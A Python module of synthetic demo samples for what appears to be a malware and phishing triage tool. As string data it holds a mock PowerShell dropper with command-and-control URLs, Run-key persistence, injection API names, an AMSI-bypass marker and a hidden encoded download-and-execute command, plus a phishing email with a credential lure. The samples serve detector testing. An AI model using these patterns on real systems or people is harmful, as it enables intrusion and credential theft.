"""Harmless synthetic test artifacts for immediate UI demonstration & pipeline verification."""
from __future__ import annotations

import zlib


def _build_benign_flate_pdf() -> bytes:
    """Construct a valid benign PDF with a zlib FlateDecode stream containing training-like prose."""
    text_body = (
        "BT /F1 12 Tf 72 720 Td "
        "(Security Awareness Training Dataset: sample phishing email text such as "
        "urgent password reset, invoice verification, wire transfer request, and "
        "account suspension notice used purely for NLP classifier benchmarking.) Tj ET"
    ).encode("latin-1")
    compressed = zlib.compress(text_body, level=9)
    objs = [
        b"1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n",
        b"2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n",
        b"3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R >>\nendobj\n",
        (
            f"4 0 obj\n<< /Length {len(compressed)} /Filter /FlateDecode >>\nstream\n".encode("latin-1")
            + compressed
            + b"\nendstream\nendobj\n"
        ),
    ]
    buf = bytearray(b"%PDF-1.5\n%\xe2\xe3\xcf\xd3\n")
    offsets = [0]
    for obj in objs:
        offsets.append(len(buf))
        buf.extend(obj)
    xref_pos = len(buf)
    buf.extend(f"xref\n0 {len(objs) + 1}\n0000000000 65535 f \n".encode("latin-1"))
    for off in offsets[1:]:
        buf.extend(f"{off:010d} 00000 n \n".encode("latin-1"))
    buf.extend(
        f"trailer\n<< /Size {len(objs) + 1} /Root 1 0 R >>\nstartxref\n{xref_pos}\n%%EOF\n".encode("latin-1")
    )
    return bytes(buf)


DEMO_SAMPLES = {
    "powershell_dropper": {
        "filename": "invoice_macro_stage2_sim.ps1",
        "description": "Harmless synthetic PowerShell staging script with simulated IOCs & APIs",
        "content": (
            "# HARMLESS SYNTHETIC THREAT-HUNTING DEMO SAMPLE (NOT REAL MALWARE)\n"
            "$c2 = 'http://cdn-update-telemetry.xyz/stage2/payload.bin'\n"
            "$backup = 'https://203.0.113.45:8443/beacon'\n"
            "$regPath = 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run'\n"
            "$dropPath = 'C:\\Users\\Public\\svchost_helper.exe'\n"
            "$mutex = 'Global\\ValkyrieDemoMutex01'\n"
            "$wallet = 'bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh'\n"
            "# Simulated API strings for static triage testing:\n"
            "# VirtualAllocEx WriteProcessMemory CreateRemoteThread IsDebuggerPresent\n"
            "$cmd = 'powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB4AGEAbQBwAGwAZQAuAG8AcgBnACcAKQA='\n"
            "# Invoke-Expression (New-Object Net.WebClient).DownloadString($c2)\n"
            "# AmsiUtils amsiInitFailed simulation marker\n"
            "# schtasks /create /tn DemoUpdate /tr $dropPath /sc onlogon\n"
        ).encode("utf-8"),
    },
    "benign_compressed_pdf": {
        "filename": "phishing_training_dataset_sample.pdf",
        "description": "Benign FlateDecode-compressed PDF with training prose, 0 scripts, 0 URLs",
        "content": _build_benign_flate_pdf(),
    },
    "spam_phishing_eml": {
        "filename": "urgent_kyc_suspension.eml",
        "description": "Simulated phishing/spam email with Reply-To mismatch & credential lure",
        "content": (
            "From: Microsoft Security <alerts@microsoft-support-notify.example.invalid>\n"
            "Reply-To: harvest-desk@suspicious-drop.xyz\n"
            "To: user@corp.local\n"
            "Subject: URGENT: Account Suspended - Verify KYC Within 2 Hours!!!\n"
            "Authentication-Results: spf=fail dkim=fail\n"
            "Content-Type: text/plain; charset=utf-8\n\n"
            "URGENT SECURITY ALERT: Your Microsoft account has been suspended due to unusual sign-in.\n"
            "Verify your identity immediately at http://bit.ly/3fakeKycVerify or your access will be terminated.\n"
        ).encode("utf-8"),
    },
    "benign_utility": {
        "filename": "sys_health_check.py",
        "description": "Clean local diagnostics utility script (expected benign verdict)",
        "content": (
            "\"\"\"Clean system health check helper.\"\"\"\n"
            "import os\n"
            "import platform\n\n"
            "def report():\n"
            "    return {\n"
            "        'system': platform.system(),\n"
            "        'release': platform.release(),\n"
            "        'cwd': os.getcwd(),\n"
            "    }\n\n"
            "if __name__ == '__main__':\n"
            "    print(report())\n"
        ).encode("utf-8"),
    },
}
